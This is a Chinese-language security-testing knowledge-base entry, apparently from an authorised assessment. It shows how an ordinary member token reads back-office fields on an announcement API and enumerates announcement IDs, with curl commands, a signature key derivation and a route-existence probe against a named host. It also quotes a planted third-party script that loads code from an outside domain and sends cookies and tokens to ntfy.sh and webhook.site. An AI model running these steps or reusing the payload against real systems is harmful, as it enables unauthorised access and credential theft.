# comprehensive-next-api 公告详情 GetModel：普通会员可读后台运营字段 + content 原样回吐已植入的窃密脚本

## 0. 定位与既有条目的关系
- 本条是「读」方向：`GET /api/common/AnnouncementInfo/GetModel/{id}` 只校验"已登录"，不校验角色/归属，
  返回体里同时带出 `sender / updateBy / platformNameId / status` 等后台运营字段，且 `content` 未经任何 HTML 转义原样回吐。
- 同站「写」方向（Update / UpdateStatus 越权改写公告 + 前端 innerHTML 渲染）见 kb#1336；
  同前缀 `SystemExInfo` 审计日志整表读取见 kb#1327。本条补的是 #1336 未覆盖的两点：
  1) 公告正文里可能已经存在**第三方植入的窃密脚本**（平台被投毒的事前证据，不是我们植入的）；
  2) 用 `GET 405+0B` vs `404+0B` 的零副作用二分法，判定公告载荷里指向的外带落点 **路由是否真实存在**。

## 1. 前置条件
- 任意自助注册的普通会员 JWT（payload scope 仅 `apis.chat|apis.client|apis.player|apis.public|offline_access`，无 admin/agent 角色）。
- **必须直连**：`curl --noproxy '*'`（本机默认 MITM 代理会改写响应，是本类目标最常见的假阴性）。
- **必须带 Origin**（建议连 Referer 一起）= 站点真实域名；网关按该头做域名校验，缺失回 400「域名信息异常」。
- 签名头：本实例实测 **GetModel 不带 `x-ts/x-nonce/x-signature` 也能过**（该族签名只强制 `LoginVHBotion`）。
  若遇 401 `Missing API request signature`，再按 kb#510 补签名：
  `key = SHA256("comprehensive-next-api-request:" + Authorization 原值)`，HMAC-SHA256，签名 path 必须带 `/api` 前缀。

## 2. 四步判据（缺一步就可能误判）

### ① 匿名基线（只证明"需要登录"，不代表有权限门）
```bash
GW=https://<api网关>; SITE=https://<主站域名>
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$GW/api/common/AnnouncementInfo/GetModel/1"
# 期望：401 + www-authenticate: Bearer + 0B
```

### ② 普通会员读单条
```bash
TOKEN='<普通会员JWT>'
curl -sk --noproxy '*' -D - "$GW/api/common/AnnouncementInfo/GetModel/1" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Accept: application/json, text/plain, */*' \
  -H "Origin: $SITE" -H "Referer: $SITE/"
```
判据：`200` + `content-type: application/json; charset=utf-8`，`data` 同时含
`id / title / sender / type / content / platformNameId / status / updateBy / updateTime`。
其中 `sender`（运营账号名）、`updateBy`、`platformNameId`、`status` 属后台字段，会员面不应下发。
实测样本：200 / 6830B，`sender="weiming"`，`content` 首字节即 `"<sCRiPt`。

### ③ 枚举证明不是单条特例
```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -o /tmp/ann$i.json -w "id=$i %{http_code} %{size_download}\n" \
    "$GW/api/common/AnnouncementInfo/GetModel/$i" \
    -H "Authorization: Bearer $TOKEN" -H "Origin: $SITE"
done
```
期望：全部 200 / `isSuccess=true`、**长度各不相同**（实测 826~6833B）= 不同实体，不是同一兜底页。
再打 `GetModel/99999` → `200 {"isSuccess":false,"errorCode":-10000,"data":null}`（业务"数据不存在"），
说明 id 可任意枚举、无归属/角色过滤。

### ④ 同族对照（定位缺口，排除"整个前缀都公开"）
```bash
curl -sk --noproxy '*' "$GW/api/common/AnnouncementInfo/MerchantAnnouncement" \
  -H "Authorization: Bearer $TOKEN" -H "Origin: $SITE"
# 期望：200 {"isSuccess":false,"errorCode":-10000,"message":"无权操作"}
```
同族其它端点做了角色校验，只有 GetModel 漏掉 → 结论是"缺角色校验"，不是"整站鉴权失效"。

## 3. content 字段判读（本条的核心增量）
服务端把 `content` 原样存储、原样回吐，不做任何 HTML 转义。取出来看首部：
```bash
python3 -c "import json;d=json.load(open('/tmp/ann1.json'))['data'];print(d['content'][:600])"
```
- **判据 A（未转义）**：content 里能直接看到 `<script` / `<svg` / `<img ... onerror` 等原始标签。
  若被转义成 `&lt;script&gt;` → **证伪，本结论不成立**。
- **判据 B（已有载荷，非我方写入）**：公告不是本次创建/修改的，正文里出现第三方域名 + 外带逻辑，
  即为平台公告写入面曾被第三方控制的证据（结合 kb#1336「普通会员即可 Update 任意公告」，可解释成因）。
  本实例实测存在的载荷结构（静态读取，未执行）：
  - `<script src=//x.cdnserver.vip/WmXM>`、`<svg onload=...>`、`<img src=x onerror=...>`；
  - 采集 `location.href / origin / title / UA / document.cookie / localStorage / sessionStorage`，
    key 匹配 `token|auth|jwt|session|key|user|admin` 的值全量带出；
  - base64 后同时 `POST` 到 `ntfy.sh/<topic>` 与 `webhook.site/<uuid>`；
  - 再用窃到的 Bearer + 头 `x-response-encrypt: false`，以 `{description,type:1,state:0}` POST 到本站多个网关的
    `/api/common/SystemExInfo/Create` —— 把平台自己的站内消息接口当第二外带仓库。
- 研判要点：载荷存在 ≠ 我们可用。它的价值是①证明平台上游客/后台会话曾被持续外带；
  ②给出"后台/客服端一旦渲染该公告即失窃 cg_token / cg_agent_token / cookie"的路径。
- **纪律**：按任务边界不要跟随 `x.cdnserver.vip / ntfy.sh / webhook.site` 等第三方域，只做静态读取。

## 4. 外带落点真实性：0B 路由存在性 oracle（零副作用）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$GW/api/common/SystemExInfo/Create" -H "Authorization: Bearer $TOKEN" -H "Origin: $SITE"
# 405 + 0B = 路由存在、方法不匹配（POST 才是它的方法）
# 404 + 0B = 路由不存在
# 对照：/api/NoSuchZZZ → 404 + 0B
```
用这个二分即可在不发任何写请求的前提下判断公告载荷指向的 `SystemExInfo/Create` 不是死链。
**不要为了"确认"去 POST 该写接口**——会往站内消息表写脏数据。

## 5. 常见失败原因（排错顺序）
| 现象 | 原因 |
|---|---|
| `000` / TLS EOF / 响应离谱 | 走了本机代理，必须 `--noproxy '*'` |
| `401` 且 0B | 没带 Authorization（基线正常）或 token 过期（该族 JWT 72h） |
| `401 Missing API request signature` | 该构建强制签名；按 kb#510 补（path 带 `/api`，body 参与 hash） |
| `400 域名信息异常` | 缺 Origin/Referer，或填了非本站域名 |
| 200 但 `errorCode=-10000` | id 不存在，或该构建已修补为返回业务错误；换有效 id 复测 |
| 200 但 content 为空 | 字段读错：是 `data.content` |
| content 中标签被转义 | 证伪，本结论不成立 |
| 200 但只返回自己的公告 | 拿到的是管理员/代理身份，或接口已加归属过滤 → 判死 |

## 6. 边界与定级
- **只读**：只调 `GetModel`；不碰 `Update / UpdateStatus / Create / Delete`（写方向见 kb#1336，且改动必须回滚）。
- 不触达任何第三方域（`cdnserver.vip / ntfy.sh / webhook.site`）。
- 定级口径：medium —— 后台运营字段泄露 + content 未转义回吐可确证；
  "管理端/客服端真的用 innerHTML 渲染该 content" 若**未验证**，不要升 high；已验证渲染链再升。

## 7. 实测记录（2026-11-10，task#155）
- 主机：`https://583-api1.doeuqa.vip`（同后端 5 网关），`curl -sk --noproxy '*'` 直连 174.35.102.180 边缘。
- 身份：自建普通会员 `qu1s1og2pd` / `account_id 4373652`（scope 无 admin）。
- ① 匿名 → 401 / 0B；② 带 token `GetModel/1` → 200 / 6830B，含 `sender/updateBy/platformNameId/status` +
  `content="<sCRiPt sRC=//x.cdnserver.vip/WmXM>…"`；③ id 1..6 全 200/isSuccess=true（826~6833B），99999 → -10000；
  ④ `MerchantAnnouncement` → 「无权操作」；⑤ `GET SystemExInfo/Create` → 405/0B，`/api/NoSuchZZZ` → 404/0B。